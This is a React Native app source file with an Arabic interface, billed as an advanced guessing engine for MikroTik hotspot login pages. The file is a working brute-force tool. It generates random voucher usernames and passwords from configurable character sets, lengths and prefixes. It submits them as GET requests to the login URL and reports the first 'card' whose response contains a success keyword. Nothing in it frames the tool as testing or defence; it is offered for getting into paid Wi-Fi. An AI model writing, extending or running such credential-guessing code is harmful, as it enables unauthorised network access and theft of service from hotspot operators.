import React, { useState, useRef } from 'react';
import { SafeAreaView, Text, View, StyleSheet, TextInput, TouchableOpacity, ScrollView, Alert } from 'react-native';

export default function App() {
  const [url, setUrl] = useState('http://192.168.1.1/login');
  const [networkType, setNetworkType] = useState('1'); // 1, 2, 3
  const [charSet, setCharSet] = useState('1'); // 1: numbers, 2: letters, 3: both
  const [length, setLength] = useState('4');
  const [prefix, setPrefix] = useState('');
  const [suffix, setSuffix] = useState('');
  const [attempts, setAttempts] = useState('100');
  const [keyword, setKeyword] = useState('status');
  
  // Password fields for network type 3
  const [passLength, setPassLength] = useState('4');
  const [passPrefix, setPassPrefix] = useState('');
  const [passSuffix, setPassSuffix] = useState('');
  const [passCharSet, setPassCharSet] = useState('1');

  const [logs, setLogs] = useState('التطبيق جاهز...');
  const [isRunning, setIsRunning] = useState(false);
  const [foundCard, setFoundCard] = useState('');
  const [progress, setProgress] = useState(0);
  
  const stopRef = useRef(false);

  const getChars = (type) => {
    if (type === '1') return "0123456789";
    if (type === '2') return "abcdefghijklmnopqrstuvwxyz";
    return "1234567890abcdefghijklmnopqrstuvwxyz";
  };

  const genRandom = (chars, len) => {
    let res = "";
    let c = chars;
    while (c.length < len) c += chars;
    for (let i = 0; i < len; i++) {
      res += c.charAt(Math.floor(Math.random() * c.length));
    }
    return res;
  };

  const handleStart = async () => {
    setIsRunning(true);
    stopRef.current = false;
    setFoundCard('');
    setProgress(0);
    setLogs('بدء التخمين...');

    const count = parseInt(attempts) || 100;
    const len = (parseInt(length) || 4) - (prefix.length + suffix.length);
    const chars = getChars(charSet);

    for (let i = 1; i <= count; i++) {
      if (stopRef.current) {
        setLogs(prev => prev + '\n⏹ تم الإيقاف.');
        break;
      }

      let rand = genRandom(chars, len > 0 ? len : 1);
      let username = prefix + rand + suffix;
      let reqUrl = `${url}?username=${username}`;
      let passDisplay = '';

      if (networkType === '2') {
        reqUrl += `&password=${username}`;
        passDisplay = username;
      } else if (networkType === '3') {
        const pLen = (parseInt(passLength) || 4) - (passPrefix.length + passSuffix.length);
        const pChars = getChars(passCharSet);
        let randP = genRandom(pChars, pLen > 0 ? pLen : 1);
        let password = passPrefix + randP + passSuffix;
        reqUrl += `&password=${password}`;
        passDisplay = password;
      }

      try {
        let logMsg = `[${i}/${count}] جرب: ${username}`;
        if (networkType === '3') logMsg += ` | Pass: ${passDisplay}`;
        setLogs(logMsg);

        const response = await fetch(reqUrl);
        
        if (response.ok) {
          const text = await response.text();
          if (text.includes(keyword)) {
            setFoundCard(username);
            setLogs(`🎉🎉🎉 نجحنا!\nالكرت: ${username}\nكلمة السر: ${passDisplay}`);
            break;
          }
        } else {
          setLogs(`❌ انقطاع في الاتصال (Status: ${response.status})`);
          break;
        }
      } catch (error) {
         setLogs(`❌ خطأ بالشبكة: ${error.message}`);
         break;
      }

      setProgress(Math.round((i / count) * 100));
      await new Promise(r => setTimeout(r, 500)); // نفس تأخير البايثون 0.5s
    }

    if (!stopRef.current && !foundCard) {
        setLogs(prev => prev + '\nانتهت المحاولات دون نتيجة.');
    }
    setIsRunning(false);
  };

  return (
    <SafeAreaView style={styles.container}>
      <ScrollView contentContainerStyle={styles.scroll}>
        <Text style={styles.headerTitle}>MikroTik Cinematic</Text>
        <Text style={styles.headerSub}>محرك التخمين المتقدم</Text>

        {/* 1. رابط الدخول */}
        <View style={styles.card}>
          <Text style={styles.cardTitle}>① رابط صفحة الدخول</Text>
          <TextInput style={styles.input} value={url} onChangeText={setUrl} placeholder="http://192.168.1.1/login" placeholderTextColor="#666" />
        </View>

        {/* 2. نوع الشبكة */}
        <View style={styles.card}>
          <Text style={styles.cardTitle}>② نوع الشبكة</Text>
          <View style={styles.row}>
            <TouchableOpacity style={[styles.btnSmall, networkType==='1' && styles.btnActive]} onPress={() => setNetworkType('1')}><Text style={styles.btnText}>1) يوزر فقط</Text></TouchableOpacity>
            <TouchableOpacity style={[styles.btnSmall, networkType==='2' && styles.btnActive]} onPress={() => setNetworkType('2')}><Text style={styles.btnText}>2) يوزر + باس مخفي</Text></TouchableOpacity>
            <TouchableOpacity style={[styles.btnSmall, networkType==='3' && styles.btnActive]} onPress={() => setNetworkType('3')}><Text style={styles.btnText}>3) يوزر + باس</Text></TouchableOpacity>
          </View>
        </View>

        {/* 3. إعدادات الكرت */}
        <View style={styles.card}>
          <Text style={styles.cardTitle}>③ إعدادات الكرت (اليوزر)</Text>
          <View style={styles.row}>
            <TouchableOpacity style={[styles.btnSmall, charSet==='1' && styles.btnActive]} onPress={() => setCharSet('1')}><Text style={styles.btnText}>أرقام</Text></TouchableOpacity>
            <TouchableOpacity style={[styles.btnSmall, charSet==='2' && styles.btnActive]} onPress={() => setCharSet('2')}><Text style={styles.btnText}>حروف</Text></TouchableOpacity>
            <TouchableOpacity style={[styles.btnSmall, charSet==='3' && styles.btnActive]} onPress={() => setCharSet('3')}><Text style={styles.btnText}>أرقام وحروف</Text></TouchableOpacity>
          </View>
          <View style={styles.row}>
            <TextInput style={[styles.input, {flex:1, marginRight:5}]} value={length} onChangeText={setLength} placeholder="الطول" keyboardType="numeric" placeholderTextColor="#666" />
            <TextInput style={[styles.input, {flex:1}]} value={attempts} onChangeText={setAttempts} placeholder="المحاولات" keyboardType="numeric" placeholderTextColor="#666" />
          </View>
          <TextInput style={styles.input} value={prefix} onChangeText={setPrefix} placeholder="البداية الثابتة" placeholderTextColor="#666" />
          <TextInput style={styles.input} value={suffix} onChangeText={setSuffix} placeholder="النهاية الثابتة" placeholderTextColor="#666" />
        </View>

        {/* إعدادات الباسورد (إذا كان النوع 3) */}
        {networkType === '3' && (
          <View style={styles.card}>
            <Text style={styles.cardTitle}>④ إعدادات الباسورد</Text>
            <TextInput style={styles.input} value={passLength} onChangeText={setPassLength} placeholder="طول الباسورد" keyboardType="numeric" placeholderTextColor="#666" />
            <TextInput style={styles.input} value={passPrefix} onChangeText={setPassPrefix} placeholder="بداية الباسورد" placeholderTextColor="#666" />
            <TextInput style={styles.input} value={passSuffix} onChangeText={setPassSuffix} placeholder="نهاية الباسورد" placeholderTextColor="#666" />
          </View>
        )}

        {/* الكلمة المفتاحية */}
        <View style={styles.card}>
          <Text style={styles.cardTitle}>⑤ الكلمة المفتاحية للنجاح</Text>
          <TextInput style={styles.input} value={keyword} onChangeText={setKeyword} placeholder="default: status" placeholderTextColor="#666" />
        </View>

        {/* أزرار التحكم */}
        <View style={styles.row}>
          <TouchableOpacity style={[styles.btn, styles.btnStart]} onPress={handleStart} disabled={isRunning}>
            <Text style={styles.btnText}>▶ ابدأ</Text>
          </TouchableOpacity>
          <TouchableOpacity style={[styles.btn, styles.btnStop]} onPress={() => { stopRef.current = true; setIsRunning(false); }} disabled={!isRunning}>
            <Text style={styles.btnText}>⏹ إيقاف</Text>
          </TouchableOpacity>
        </View>

        {/* شريط التقدم */}
        <View style={styles.progressBg}>
           <View style={[styles.progressFill, {width: `${progress}%`}]} />
        </View>

        {/* الكرت الأخضر */}
        {foundCard ? (
          <View style={styles.greenCard}>
            <Text style={styles.greenText}>🎫 الكرت الصحيح: {foundCard}</Text>
          </View>
        ) : null}

        {/* السجل */}
        <View style={styles.cardLog}>
          <Text style={styles.cardTitle}>📋 السجل المباشر</Text>
          <Text style={styles.logText}>{logs}</Text>
        </View>

      </ScrollView>
    </SafeAreaView>
  );
}

const styles = StyleSheet.create({
  container: { flex: 1, backgroundColor: '#0B0F19' },
  scroll: { padding: 15 },
  headerTitle: { fontSize: 26, fontWeight: 'bold', color: '#00E5FF', textAlign: 'center', marginTop: 10 },
  headerSub: { fontSize: 14, color: '#8892B0', textAlign: 'center', marginBottom: 20 },
  card: { backgroundColor: '#151C2C', padding: 15, borderRadius: 12, marginBottom: 15, borderWidth: 1, borderColor: '#233148' },
  cardTitle: { color: '#00E5FF', fontSize: 15, marginBottom: 10, fontWeight: 'bold' },
  input: { backgroundColor: '#0B0F19', color: '#FFF', padding: 10, borderRadius: 8, marginBottom: 10, borderWidth: 1, borderColor: '#233148' },
  row: { flexDirection: 'row', justifyContent: 'space-between', marginBottom: 10, flexWrap: 'wrap' },
  btnSmall: { backgroundColor: '#233148', padding: 10, borderRadius: 8, flex: 1, marginHorizontal: 2, alignItems: 'center' },
  btnActive: { backgroundColor: '#00E5FF' },
  btnText: { color: '#000', fontWeight: 'bold', fontSize: 12 },
  btn: { padding: 15, borderRadius: 8, alignItems: 'center', flex: 1, marginHorizontal: 5 },
  btnStart: { backgroundColor: '#00E676' },
  btnStop: { backgroundColor: '#FF1744' },
  progressBg: { height: 10, backgroundColor: '#233148', borderRadius: 5, marginVertical: 15, overflow: 'hidden' },
  progressFill: { height: '100%', backgroundColor: '#00E5FF' },
  greenCard: { backgroundColor: '#00E676', padding: 20, borderRadius: 12, alignItems: 'center', marginBottom: 15 },
  greenText: { color: '#000', fontWeight: 'bold', fontSize: 16 },
  cardLog: { backgroundColor: '#0B0F19', padding: 15, borderRadius: 12, marginBottom: 15, borderWidth: 1, borderColor: '#233148', minHeight: 100 },
  logText: { color: '#64FFDA', fontFamily: 'monospace', marginTop: 5, fontSize: 13, lineHeight: 20 },
});
